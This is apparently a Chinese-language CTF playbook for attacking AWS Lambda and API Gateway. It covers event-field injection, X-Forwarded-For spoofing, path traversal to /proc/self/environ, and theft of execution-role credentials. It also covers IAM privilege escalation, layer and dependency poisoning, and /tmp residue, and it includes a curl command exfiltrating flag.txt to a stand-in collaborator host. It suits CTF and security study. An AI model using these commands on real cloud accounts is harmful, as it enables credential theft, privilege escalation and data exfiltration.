---
title: "CTF Web - AWS Lambda 与事件注入"
categories: ["web"]
topics:
  - "事件源（API Gateway/S3/SQS）到 handler 的事件对象形状"
  - "event 字段注入与代理集成差异"
  - "环境变量、执行角色与凭据获取路径"
  - "Layer 与依赖投毒、/tmp 跨请求残留"
  - "CloudWatch 日志与错误回带"
signals:
  - "环境变量含 AWS_LAMBDA_FUNCTION_NAME、LAMBDA_TASK_ROOT=/var/task、_HANDLER=index.handler"
  - "环境变量直接出现 AWS_ACCESS_KEY_ID/AWS_SECRET_ACCESS_KEY/AWS_SESSION_TOKEN"
  - "响应头含 x-amzn-RequestId、x-amz-apigw-id 或 apigw-requestid"
  - "URL 形如 https://<id>.lambda-url.<region>.on.aws/ 或 execute-api.<region>.amazonaws.com/<stage>"
  - "错误体为 {\"message\":\"Internal Server Error\"}，日志组为 /aws/lambda/<fn>"
  - "事件体含 \"version\":\"2.0\"、\"rawPath\"、\"requestContext\"、\"isBase64Encoded\""
  - "文件系统只有只读的 /var/task 与可写的 /tmp，进程 cwd 为 /var/task"
load_when: "目标疑似 Serverless/Function URL/API Gateway，需要判断事件对象如何进 handler、能否从环境变量或角色权限拿到 flag 时加载本文"
---

# CTF Web - AWS Lambda 与事件注入

> **适用版本**：AWS Lambda（运行时 python3.8–3.13、nodejs18.x–22.x、java21、provided.al2023），API Gateway REST/HTTP API payload 1.0/2.0，Lambda@Edge（nodejs 运行时，无环境变量）
> **最后更新**：2026-12-13
> **覆盖**：事件对象形状与字段注入、代理集成差异、环境变量与执行角色、Layer/依赖投毒、/tmp 残留与冷启动、CloudWatch 日志侧信道
> **参考**：AWS Lambda Developer Guide（runtime environment、env vars、layers、runtimes API）、API Gateway 代理集成文档、S3/SQS 事件通知文档

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**判据（看到 X 说明 Y）**

1. 响应头有 `x-amzn-RequestId` / `x-amz-apigw-id`，说明前面是 API Gateway REST API；`apigw-requestid` 是 HTTP API 的写法，两者混用即可判断 API 类型。
2. `X-Amzn-Trace-Id: Root=1-...;Sampled=0` 说明启用了 X-Ray 或至少经过 API Gateway 链路，可用来关联日志。
3. `Server: cloudfront` + `Via: 1.1 <id>.cloudfront.net (CloudFront)` 且 URL 形如 `*.lambda-url.<region>.on.aws`，说明是 Function URL（走 CloudFront 前置），鉴权可能是 `NONE`。
4. 出错时固定返回 `{"message":"Internal Server Error"}`，说明 handler 抛异常被 API Gateway 兜底，真实堆栈在 CloudWatch `/aws/lambda/<fn>` 里。
5. REST API 上访问不存在的路径返回 `{"message":"Missing Authentication Token"}`，说明是 REST API 且无 `{proxy+}` 通配；HTTP API 则返回 `{"message":"Not Found"}`。
6. 进程环境里能读到 `AWS_LAMBDA_FUNCTION_NAME`、`LAMBDA_TASK_ROOT=/var/task`、`_HANDLER`，说明代码就在 Lambda 运行时内，`/proc/self/environ` 也含同一批值。
7. `AWS_LAMBDA_RUNTIME_API=127.0.0.1:9001`，说明是自定义运行时或可访问 Runtime API，这个本地端口是事件泄漏与响应篡改的入口。
8. 环境里直接有 `AWS_ACCESS_KEY_ID`/`AWS_SECRET_ACCESS_KEY`/`AWS_SESSION_TOKEN`，说明是该函数的执行角色临时凭据；**Lambda 内没有 169.254.169.254 IMDS**，别照 EC2 的思路打。
9. 文件系统只有 `/var/task`（只读）、`/opt`（Layer 挂载，只读）与 `/tmp`（可写，512 MB 起，最大 10240 MB），说明无持久盘，写马必须落 `/tmp`。
10. CloudWatch 里日志流名为 `<日期>/[$LATEST]<32位hex>`，说明看的是函数版本；带别名（如 `prod`）的流名会显示别名而非 `$LATEST`。

**决策（看到 X → 下一步）**

| 观测 | 下一步动作 |
| --- | --- |
| Function URL 且 `AuthType: NONE` | 直接构造 v2 事件体打业务逻辑，先测路径与 query 注入 |
| 有 API Gateway 但路径 403 | 试 `{proxy+}` 与 `$default` 路由、大小写与尾斜杠变体，确认是否只是路由匹配问题 |
| 已能读 `/tmp` 且函数是共享租户服务 | 检查上一个请求留下的文件名，优先找 token/缓存/上传临时文件 |
| 拿到环境变量里的 AWS 凭据 | `aws sts get-caller-identity` 定身份，再按角色策略找 `secretsmanager`/`ssm`/`s3` |
| 只有单点注入（如路径穿越读文件） | 目标是 `/var/task` 源码与 `/proc/self/environ`，先拿源码再找硬编码 key |
| 有 `lambda:UpdateFunctionCode` | 直接改自己的代码以同角色执行，比找提权链快 |
| 能写 `/tmp` 且函数被复用 | 做跨请求残留：把数据写 `/tmp` 等下一个受害者请求触发回显 |

**按序补测清单（命中即止）**

1. `curl -sI https://<url>` 看 `x-amzn-RequestId`/`apigw-requestid`/`x-amz-apigw-id`，先定 API 类型。
2. 发一个畸形请求看错误体：`Internal Server Error` 说明 handler 崩了，`Missing Authentication Token` 说明路由没匹配。
3. 试 `GET /?a=1&a=2` 与 `?a[]=1`，对比 handler 取到的是最后值还是数组，判断 query 解析实现。
4. 试 `X-Forwarded-For`、`X-Forwarded-Proto`、`X-Amzn-Trace-Id` 覆盖，看应用是否信任这些头做 IP/协议判断。
5. 触发一次可控异常（超长 body、非 UTF-8、`isBase64Encoded` 期望差异），确认是否回显堆栈或库版本。
6. 若已进运行时，`env | sort`、`cat /proc/self/environ`、`ls -la /var/task /opt /tmp`，再决定读源码还是外带凭据。

## 核心知识点

### 事件源到 handler 的绑定与请求形状

- handler 签名固定为 `def handler(event, context)`（Node 为 `exports.handler = async (event, context) => {}`），`event` 是事件源产出的 JSON，`context` 只带 `function_name`、`memory_limit_in_mb`、`aws_request_id`、`get_remaining_time_in_millis()`。
- REST API 代理集成（payload 1.0）的字段：`resource`、`path`、`httpMethod`、`headers`、`multiValueHeaders`、`queryStringParameters`、`multiValueQueryStringParameters`、`pathParameters`、`stageVariables`、`requestContext`、`body`、`isBase64Encoded`。
- HTTP API / Function URL（payload 2.0）的字段：`version:"2.0"`、`routeKey`、`rawPath`、`rawQueryString`、`cookies`、`headers`、`queryStringParameters`、`requestContext.http.{method,path,sourceIp}`、`body`、`isBase64Encoded`；**没有** `multiValueHeaders`，多值头被合并成逗号串。
- 响应形状：1.0 用 `{statusCode, headers, multiValueHeaders, body, isBase64Encoded}`；2.0 用 `{statusCode, headers, cookies, body, isBase64Encoded}`，`cookies` 是数组，写成 `headers['Set-Cookie']` 在 2.0 下会丢。
- `body` 为 `null` 而不是空串时，很多框架的 `request.get_json()` 会抛 `UnsupportedMediaType`，这条差异常被用来触发 500 暴露堆栈。
- `isBase64Encoded: true` 表示二进制体，需要 `base64.b64decode`；若代码无条件 `json.loads(event['body'])`，发二进制即可稳定触发异常。
- `pathParameters` 在 `{proxy+}` 路由下是整段路径（含斜杠），`{id}` 只匹配单段；路由 `/{proxy+}` 与 `/$default` 的匹配优先级不同，前者优先。
- `stageVariables` 来自部署阶段配置，攻击者不可直接改，但若代码把它拼进 URL/ARN，就是服务端可控注入点。
- `requestContext.authorizer` 只在配置了 Lambda/Cognito authorizer 时存在；无 authorizer 时该键缺失，代码若 `.get('authorizer', {}).get('claims')` 就会拿到空值而不是报错。
- S3 事件：`Records[].s3.object.key` 是 **URL 编码**的（空格为 `+`，加号为 `%2B`），`eventName` 形如 `ObjectCreated:Put`、`ObjectCreated:CompleteMultipartUpload`。
- SQS 事件：`Records[].body` 是字符串（可能是嵌套 JSON），`messageAttributes` 带类型信息；批处理失败要返回 `{"batchItemFailures":[{"itemIdentifier": msgId}]}`。
- API Gateway 的同步调用超时上限 29 s，Lambda 本身最长 900 s；异步调用重试 2 次并有 DLQ，事件体上限 256 KB（同步 6 MB）。

```json
{
  "version": "2.0",
  "routeKey": "$default",
  "rawPath": "/api/user/1",
  "rawQueryString": "debug=1&id=2",
  "cookies": ["session=abc"],
  "headers": {"x-forwarded-for": "1.2.3.4", "content-type": "application/json"},
  "queryStringParameters": {"debug": "1", "id": "2"},
  "requestContext": {"http": {"method": "GET", "path": "/api/user/1", "sourceIp": "1.2.3.4"}},
  "body": null,
  "isBase64Encoded": false
}
```

### 事件字段注入：路径、头、请求体

- 头名大小写：1.0 会保留客户端原始大小写并额外提供小写副本的行为随版本变化，2.0 统一小写；代码里用 `event['headers']['X-Forwarded-For']` 在 2.0 下恒为 `KeyError`，用 `.get()` 则静默失效，两种都是可利用的守卫绕过。
- `X-Forwarded-For` 由 API Gateway 追加客户端 IP，但客户端可先自带一段；只取第一个值做 IP 白名单即可伪造。
- `multiValueHeaders` 与 `headers` 可能不一致：WAF/规则检查 `headers`，应用读 `multiValueHeaders`（或反之），构造同名头两份不同值即可差分。
- `rawPath` 未规范化：`/admin/../public`、`//admin`、`/%2e%2e/admin` 在 `rawPath` 与 `requestContext.http.path` 里可能不同，代码用哪个就绕哪个。
- `queryStringParameters` 是「最后值胜出」还是「第一个值胜出」由 API Gateway 决定，`?debug=0&debug=1` 可让 WAF 看到 `0`、应用看到 `1`。
- `pathParameters.proxy` 可含 `%2f`、`..`、空段，直接拼进文件路径或下游 URL 就是穿越/SSRF。
- 请求体类型混淆：`Content-Type: application/json` 但 body 是数组/字符串，`json.loads` 后类型与预期不符，`.get()` 抛 `AttributeError`，可用来打异常分支。
- Node 侧 `JSON.parse` 产生的 `__proto__` 是**自有属性**，本身不污染原型；但 `Object.assign(target, event)` 会触发 `__proto__` setter 改掉 target 原型，`lodash.merge`/`defaultsDeep` 同理，之后任何读 `target.isAdmin` 的地方都命中污染值。
- 事件对象伪造：把 API Gateway 形状的 JSON 塞进 SQS body 或 S3 对象内容，下游消费者若把 `body` 当事件用，`requestContext.authorizer.claims` 就可被完全伪造。
- `cookies` 数组（2.0）与 `Cookie` 头（1.0）解析差异：应用取 `cookies[0]` 时，攻击者可发多个 `Cookie` 头让 CDN 与 Lambda 看到不同顺序。

```python
# 差分子请求：同一路径用 rawPath 与规范化 path 触发不同分支
import json, urllib.request
BASE = "https://<id>.lambda-url.<region>.on.aws"
def probe(path):
    req = urllib.request.Request(BASE + path, headers={"X-Forwarded-For": "127.0.0.1"})
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, r.read(200)
    except Exception as e:
        return type(e).__name__, str(e)[:200]
for p in ["/admin", "/admin/../public", "/%2e%2e/admin", "//admin", "/admin%2f..%2fpublic"]:
    print(p, probe(p))
```

### 环境变量、执行角色与凭据获取

- 运行时注入的环境变量：`AWS_LAMBDA_FUNCTION_NAME`、`AWS_LAMBDA_FUNCTION_VERSION`、`AWS_LAMBDA_FUNCTION_MEMORY_SIZE`、`AWS_LAMBDA_LOG_GROUP_NAME`、`AWS_LAMBDA_LOG_STREAM_NAME`、`AWS_REGION`、`AWS_EXECUTION_ENV`（如 `AWS_Lambda_python3.12`）、`LAMBDA_TASK_ROOT=/var/task`、`LAMBDA_RUNTIME_DIR=/var/runtime`、`_HANDLER`、`AWS_LAMBDA_RUNTIME_API`、`TZ=:UTC`。
- 凭据三元组 `AWS_ACCESS_KEY_ID`/`AWS_SECRET_ACCESS_KEY`/`AWS_SESSION_TOKEN` 直接出现在环境里，有效期通常与函数生命周期同量级（数小时），不是 IMDS 轮转模型。
- Lambda **不提供** `169.254.169.254` 元数据服务；打这个地址只会在 VPC 配置下超时，别把 EC2 的 SSRF 套路直接搬过来。
- 角色权限常配成 `"Action": "*", "Resource": "*"` 或 `s3:*`；一旦拿到凭据，先用 `aws sts get-caller-identity` 拿 Account/RoleArn，再 `aws iam list-attached-role-policies` + `list-role-policies`。
- 高价值动作：`secretsmanager:GetSecretValue`、`ssm:GetParameter(s)`（需 `--with-decryption`）、`s3:GetObject`、`dynamodb:Scan`、`lambda:GetFunction`（返回代码的预签名下载 URL）、`lambda:UpdateFunctionCode`。
- 提权路径：`lambda:UpdateFunctionCode` 改自家函数 → 用同角色重跑；有 `iam:PassRole` + `lambda:CreateFunction` 则新建函数挂更高权限角色；有 `iam:CreateAccessKey`/`AttachRolePolicy` 则直接持久化。
- `lambda:InvokeFunction` 可打同账号内其它函数，若目标函数信任调用方（混淆代理），可借其更高权限角色。
- 定义在函数配置里的敏感项（DB 密码、API key）若是明文 `Variables`，会随 `GetFunctionConfiguration` 一起返回；KMS 加密只保护静态存储，不阻止有 `lambda:GetFunctionConfiguration` 的主体读取。
- 环境变量修改会触发新版本/新执行环境，`$LATEST` 与已发布版本共享同一函数的变量集，但别名可指向旧版本。

### Layer、依赖与代码投毒

- Layer 解包到 `/opt`，Python 层有效路径为 `/opt/python`，Node 为 `/opt/nodejs/node_modules`；5 层上限、解压后总计 250 MB。
- 函数代码在 `/var/task`（只读），运行时把 `/var/task` 加入 `sys.path`/`NODE_PATH` 之前，`/opt` 的优先级由运行时决定——同名模块可能被层覆盖。
- 投毒路线一：有 `lambda:UpdateFunctionConfiguration` 时挂载攻击者层，层里的 `python/sitecustomize.py` 或 `nodejs/node_modules/<dep>/index.js` 会先于业务代码执行。
- 投毒路线二：层由共享构建流水线产出，攻击 CI 即污染所有引用该层的函数。
- 投毒路线三：`requirements.txt` 里的依赖名抢注/相似名（`reqeusts`），或 `pip install` 未锁哈希；构建期即执行 `setup.py`。
- `/opt` 只读但可执行，放置 ELF 或 shell 脚本后由业务代码 `subprocess` 调用即可；`/opt/bin` 常被自建镜像加入 `PATH`。
- 容器镜像函数（`ImageUri`）的入口为 `ENTRYPOINT`，可用 `aws lambda update-function-code --image-uri` 换镜像，等价于改代码。
- 检测投毒是否生效：`ls -la /opt`、`python -c "import sys;print(sys.path)"`、`node -p "module.paths"`、比对 `sha256sum` 与构建产物。

### /tmp、冷启动与跨请求状态

- `/tmp` 默认 512 MB，可配到 10240 MB（`EphemeralStorage.Size`）；执行环境被复用时 `/tmp` 内容保留，这是跨请求数据泄漏与持久化的核心。
- 冷启动分 `Init` 与 `Invoke` 两阶段：`Init` 里 `import` 的模块级全局变量会在后续请求复用，把用户数据存到模块级变量即跨用户泄漏。
- 复用条件：同一函数、同一版本/别名、同一执行环境；并发扩缩容会新建环境，所以「写 `/tmp` 等下一个请求」本质是概率问题，需高频调用提高命中率。
- 常见落点：`/tmp/uuid.zip`（上传临时文件）、`/tmp/<user>.json`（按用户缓存）、`/tmp/chromium`（无头浏览器缓存）、`/tmp/.aws/credentials`。
- 安全写法是每次请求用 `tempfile.mkstemp()` 并 `finally: os.unlink()`；CTF 里看到 `tempfile.NamedTemporaryFile(delete=False)` 就记一笔。
- 冷启动延迟（数百 ms 到数秒）可作为侧信道：用响应时间区分「命中已有环境」与「新建环境」，配合 `/tmp` 探测确认复用。
- 预留并发（reserved concurrency）设 0 等于关停函数，是 DoS 面；设 1 可强制串行，让 `/tmp` 残留几乎必中。

### 日志、追踪与错误回带

- 日志组固定 `/aws/lambda/<function-name>`，流名 `<YYYY/MM/DD>/[$LATEST]<32hex>`，权限由执行角色上的 `logs:CreateLogStream`/`PutLogEvents` 决定。
- `print(event)` 是最常见的泄漏源：Authorization、Cookie、query 里的 token 全进 CloudWatch；拿到 `logs:FilterLogEvents` 或 `logs:GetLogEvents` 即可回捞。
- `context.aws_request_id` 与响应头 `x-amzn-RequestId` 一致，可用它把一次请求关联到日志流。
- X-Ray 段里含下游调用的 URL 与部分 header；`AWS_XRAY_DAEMON_ADDRESS` 暴露在环境里，`Sampled=1` 时链路更全。
- API Gateway 的 access log（若开启）在 `/aws/apigateway/<api-id>`，含 `requestId`、`ip`、`status`、`integrationLatency`，与函数日志用 request id 关联。
- 未捕获异常只在日志里，HTTP 侧永远是 500；`{"errorMessage":..., "errorType":..., "stackTrace":[...]}` 这种体是直接调用 Lambda（SDK/CLI）才有的返回格式，经 API Gateway 会被替换成 `Internal Server Error`。
- 空响应 `502 Bad Gateway` 多因 handler 返回值不是合法结构（缺 `statusCode` 或返回 `None`），不是后端不可达。
- 日志保留期默认「永不过期」，泄漏窗口远大于函数生命周期，拿 flag 后优先清 `logs:DeleteLogGroup`? 不现实，改为接受风险并只外带必要数据。

## 攻击链与解题流程

### Step 1：判定入口类型与事件形状

**目的**：确认是 Function URL、REST API、HTTP API 还是 S3/SQS 触发，决定构造 1.0 还是 2.0 事件。

**命令**：`curl -s -D - -o /dev/null https://<url> | grep -Ei 'x-amzn|apigw|via|server'; curl -s https://<url>/__nope__ -w '\n%{http_code}\n'`

**失败分支**：被 CloudFront/WAF 拦时改用 `Host` 头直连源站或试 `*.execute-api.*` 域名；若返回 `Missing Authentication Token` 说明是 REST API 且路径未匹配，改试 `/{stage}/` 前缀与 `{proxy+}`。

### Step 2：枚举路由与注入面

**目的**：找出 handler 实际接受的路径、参数、头，定位可注入字段。

**命令**：`for p in / /api /api/v1 /admin /health /_debug; do printf '%s ' "$p"; curl -s -o /dev/null -w '%{http_code}\n' "https://<url>$p"; done; curl -s "https://<url>/?debug=1&debug=0"`

**失败分支**：全 403/404 时改看 `OPTIONS` 与 `HEAD`，或从 `Set-Cookie`/`WWW-Authenticate` 判断框架；仍无信息则触发异常（超长 body、非法 JSON）看是否回显堆栈与库版本。

### Step 3：用注入读到源码或环境

**目的**：拿到 `/var/task` 源码、`/proc/self/environ` 里的变量，或直接执行命令/读文件。

**命令**：`curl -s "https://<url>/api/file?name=../../var/task/app.py"; curl -s "https://<url>/api/file?name=/proc/self/environ" | tr '\0' '\n' | grep -E 'AWS_|FLAG'`

**失败分支**：路径被过滤时试 URL 双重编码 `%252e%252e`、绝对路径、`/proc/self/cwd`、`/proc/1/root`；无文件读则转向 SSTI/命令注入，或用 `python -c` 伪协议。

### Step 4：用执行角色权限取 flag

**目的**：把环境里的临时凭据换成 `secretsmanager`/`ssm`/`s3` 里的 flag，或直接改代码以同角色执行。

**命令**：`aws sts get-caller-identity; aws secretsmanager list-secrets --query 'SecretList[].Name'; aws ssm get-parameters-by-path --path / --recursive --with-decryption --query 'Parameters[].{n:Name,v:Value}' --output text; aws s3 ls`

**失败分支**：`AccessDenied` 时逐条试 `iam:List*` 找可读资源，或用 `lambda:GetFunction` 下载自家源码找硬编码 key；有 `lambda:UpdateFunctionCode` 则上传新代码，让新代码以同角色读所有可读资源。

### Step 5：落地与外带

**目的**：稳定取回数据，必要时做跨请求残留或持久化。

**命令**：`curl -s -X POST https://<collab>/x --data-binary @flag.txt; echo "$(date +%s) $(cat /tmp/flag)" > /tmp/.cache_$RANDOM`

**失败分支**：出网被 VPC 安全组封时改走 `s3:PutObject` 到自己可写的桶、`dynamodb:PutItem`、或写 `/tmp` 后用后续请求的回显接口读出；全都不可用时把数据编码进异常信息，靠日志外带。

## 常见变体与绕过

- **`multiValueHeaders`/`headers` 差分**：API Gateway 两份头不一致，WAF 读一份应用读另一份；判据是同一请求在 WAF 日志与被调用方看到的值不同。
- **`X-Forwarded-For` 伪造 IP 白名单**：网关追加而非替换，取第一个值即被伪造；判据是带 `X-Forwarded-For: 127.0.0.1` 后管理接口由 403 变 200。
- **`rawPath` 与 `path` 规范化差异**：`/admin/../public` 在 `rawPath` 原样保留、在 `requestContext.http.path` 已折叠；判据是两种写法返回不同状态码。
- **`isBase64Encoded` 类型混淆**：发 base64 二进制让代码 `json.loads(body)` 抛错，异常分支泄漏堆栈；判据是响应含库名与行号。
- **SQS body 内嵌伪造事件**：消费者把 `Records[].body` 当 API Gateway 事件解析，`requestContext.authorizer.claims` 可伪造；判据是提交 body 后拿到管理员视图。
- **S3 key 的 URL 解码差异**：`+` 与 `%2B` 在 `unquote` 与 `unquote_plus` 下结果不同，可造成路径穿越或扩展名绕过；判据是同一对象触发两次不同处理分支。
- **`/tmp` 跨请求残留**：函数复用执行环境，上一请求的临时文件被下一请求读到；判据是 A 用户上传的文件名出现在 B 用户的响应里。
- **模块级全局缓存泄漏**：`CACHE = {}` 在 Init 阶段创建，跨租户复用；判据是换 Cookie 后仍返回上一用户的数据。
- **Layer 覆盖同名依赖**：`/opt/python` 优先于 `/var/task`，可控层替换 `requests`；判据是 `requests.__file__` 指向 `/opt/python/...`。
- **`lambda:GetFunction` 预签名下载**：返回的 `Code.Location` 是临时 URL，可直接拉源码；判据是 `curl` 该 URL 得到 zip 且含 `index.py`。
- **Function URL 的 CORS 配置**：`AllowOrigins: ["*"]` + `AllowCredentials: true` 不合法但常被误配成反射 Origin，配合浏览器侧利用。
- **预留并发耗尽**：把 reserved concurrency 打满导致 429，用于掩盖后续动作或制造 DoS；判据是持续 429 且 CloudWatch `Throttles` 上升。

## 工具与脚本模板

- `aws sts get-caller-identity`：确认当前凭据的 Account/RoleArn，判断是否为本函数角色。
- `aws lambda get-function --function-name <fn>`：拿 `Code.Location` 预签名 URL 下载源码，`Configuration` 里含全部环境变量。
- `aws lambda get-function-configuration --function-name <fn> --query 'Environment.Variables'`：直接列环境变量（含明文密钥）。
- `aws lambda update-function-code --function-name <fn> --zip-file fileb://p.zip`：改自家代码，以同角色执行。
- `aws lambda invoke --function-name <fn> --payload '{"a":1}' out.json`：直接调用，返回体是 `errorMessage/stackTrace` 格式，绕过 API Gateway 的 500 包装。
- `aws secretsmanager get-secret-value --secret-id <name> --query SecretString --output text`：读密钥。
- `aws ssm get-parameters-by-path --path / --recursive --with-decryption`：批量读参数（缺 `--with-decryption` 只拿到密文）。
- `curl -s -H 'Content-Type: application/json' -d @evt.json https://<url>`：用自定义事件体打 Function URL。
- `curl -s http://127.0.0.1:9001/2018-06-01/runtime/invocation/next`：读 Runtime API 的下一个事件（自定义运行时/SSRF 场景）。
- `sam local start-api --env-vars env.json`：本地起 API Gateway 模拟，验证路由与 1.0/2.0 事件差异。
- `docker run --rm -v "$PWD":/var/task public.ecr.aws/lambda/python:3.12 index.handler`：本地复现运行时环境，验证 `/opt` 与 `/tmp` 行为。
- `nuclei -t http/technologies/aws -u https://<url>`：识别 Lambda/API Gateway 指纹与常见错误配置。

```python
# 依赖 requests：用 v2 事件形状探测 Function URL 的路径与头注入
import sys, requests

URL = sys.argv[1]
HEADERS = {"X-Forwarded-For": "127.0.0.1", "X-Forwarded-Proto": "https"}
PATHS = ["/", "/admin", "/admin/../public", "//admin", "/%2e%2e/admin"]

for p in PATHS:
    r = requests.get(URL.rstrip("/") + p, headers=HEADERS, timeout=10, allow_redirects=False)
    body = (r.text or "")[:120].replace("\n", " ")
    print(f"{r.status_code:>3} len={len(r.text):<6} {p:<22} {body}")
    if "Traceback" in r.text or "errorType" in r.text:
        print("[!] 疑似异常回显，改走 stack trace 路线")
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| 打 `169.254.169.254` 一直超时 | Lambda 无 IMDS，凭据直接在环境变量里 | 改读 `env` 与 `/proc/self/environ`，别再试元数据地址 |
| 响应 502 且日志无异常 | handler 返回结构缺 `statusCode`/`body` 或是 `None` | 用 `aws lambda invoke` 直调看原始返回，确认响应契约 |
| 改完代码没有生效 | 改的是 `$LATEST` 而别名指向旧版本，或 `UpdateFunctionCode` 未等待 `LastUpdateStatus=Successful` | `aws lambda get-function-configuration` 看 `LastUpdateStatus`，必要时 `update-alias` |
| `/tmp` 里写的文件下个请求读不到 | 执行环境是新建的（扩缩容/并发），不是复用 | 提高调用频率、设 `reserved concurrency=1` 强制串行，或改用外部存储 |
| 环境变量里没有 `AWS_*` 凭据 | 代码被放在非 Lambda 环境（本地/SAM）或用了自定义凭据提供者 | 检查 `AWS_EXECUTION_ENV` 与 `AWS_LAMBDA_RUNTIME_API`，两者缺失说明不在运行时内 |
| 传 `X-Forwarded-For` 后 IP 仍是网关值 | 是 HTTP API 2.0 且该头被规范化/丢弃 | 改试 `requestContext.http.sourceIp` 相关逻辑，或用 `cookies`/`routeKey` 找别的注入点 |
| `import requests` 拿到的是恶意模块 | `/opt/python` 优先级高于 `/var/task` | `python -c "import requests;print(requests.__file__)"` 核对路径与哈希 |
| Function URL 返回 403 | `AuthType: AWS_IAM`，请求未签名 | 用 `aws lambda invoke` 或 SigV4 签名后再请求 |

**验证（满足才算）**

1. 验证凭据有效：`aws sts get-caller-identity` 返回的 `Arn` 等于 `aws lambda get-function-configuration` 里的 `Role`，才算拿到本函数角色。
2. 验证命令执行：在响应里回显 `id`/`hostname` 或写入 `/tmp/<nonce>` 后能再次读出，才算有稳定执行面（仅 SSTI 回显一次不算）。
3. 验证 `/tmp` 复用：连续两次请求写/读同一个 nonce 文件名并成功，且第二次请求的 `x-amzn-RequestId` 不同于第一次，才算命中同一执行环境。
4. 验证 Layer 生效：`sys.path` 出现 `/opt/python` 且目标模块 `__file__` 指向 `/opt`，才算层覆盖成立。
5. 验证权限边界：只有 `secretsmanager:GetSecretValue` 成功返回 `SecretString`（非仅 `ListSecrets`）才算读到密钥。
6. 验证外带：Collaborator/DNS 收到请求体，或对象存储里出现目标内容，才算闭环；仅 HTTP 200 不算。

## 进阶方向

- 复现 1.0 与 2.0 的头部差异矩阵：对同一路径发送重复头、大小写变体、`Cookie` 多值，记录两种 payload 版本下 handler 收到的实际值，形成绕过字典。
- 研究 Runtime API 的 SSRF 面：在业务代码存在 SSRF 时打 `http://127.0.0.1:9001/2018-06-01/runtime/invocation/next`，验证能否窃取**下一个**请求的事件体。
- 测 `/tmp` 复用概率：固定 `reserved concurrency=1` 与默认并发两组，统计同一文件名被下一请求读到的比例，量化残留窗口。
- 分析 Layer 解析顺序：构造 `/opt/python/sitecustomize.py` 与 `/var/task` 同名模块，观察 python3.9/3.12 的 `sys.path` 顺序差异。
- 验证 `lambda:UpdateFunctionCode` 的隐性提权：在同一角色下改代码读 `secretsmanager`，对比改前改后的权限结果，确认「改代码即提权」。
- 研究基于响应时间的冷启动侧信道：用 `integrationLatency` 区分复用与新建环境，评估能否推断他人调用节奏。
- 追踪 API Gateway 的 WAF 与 Lambda 事件解析差异：构造同时触发 WAF 规则与应用分支的请求，找出两边解析不一致的字段（`rawPath`、`multiValueHeaders`）。
- 对比 Lambda@Edge 限制（无环境变量、128 MB、viewer 5 s/origin 30 s）与区域 Lambda 的差异，评估边缘函数的注入面。

## 参考来源

- AWS Lambda Developer Guide（总览）：<https://docs.aws.amazon.com/lambda/latest/dg/welcome.html>（访问于 2026-12-13）
- AWS Lambda，运行时环境与执行环境复用：<https://docs.aws.amazon.com/lambda/latest/dg/lambda-runtime-environment.html>（访问于 2026-12-13）
- AWS Lambda，环境变量：<https://docs.aws.amazon.com/lambda/latest/dg/configuration-envvars.html>（访问于 2026-12-13）
- AWS Lambda，层（Layers）：<https://docs.aws.amazon.com/lambda/latest/dg/configuration-layers.html>（访问于 2026-12-13）
- AWS Lambda，Runtime API：<https://docs.aws.amazon.com/lambda/latest/dg/runtimes-api.html>（访问于 2026-12-13）
- Amazon API Gateway，Lambda 代理集成：<https://docs.aws.amazon.com/apigateway/latest/developerguide/set-up-lambda-proxy-integrations.html>（访问于 2026-12-13）
- Amazon S3 事件通知：<https://docs.aws.amazon.com/AmazonS3/latest/userguide/EventNotifications.html>（访问于 2026-12-13）
- AWS Lambda 搭配 SQS：<https://docs.aws.amazon.com/lambda/latest/dg/with-sqs.html>（访问于 2026-12-13）
- AWS Lambda 配额与限制：<https://docs.aws.amazon.com/lambda/latest/dg/gettingstarted-limits.html>（访问于 2026-12-13）
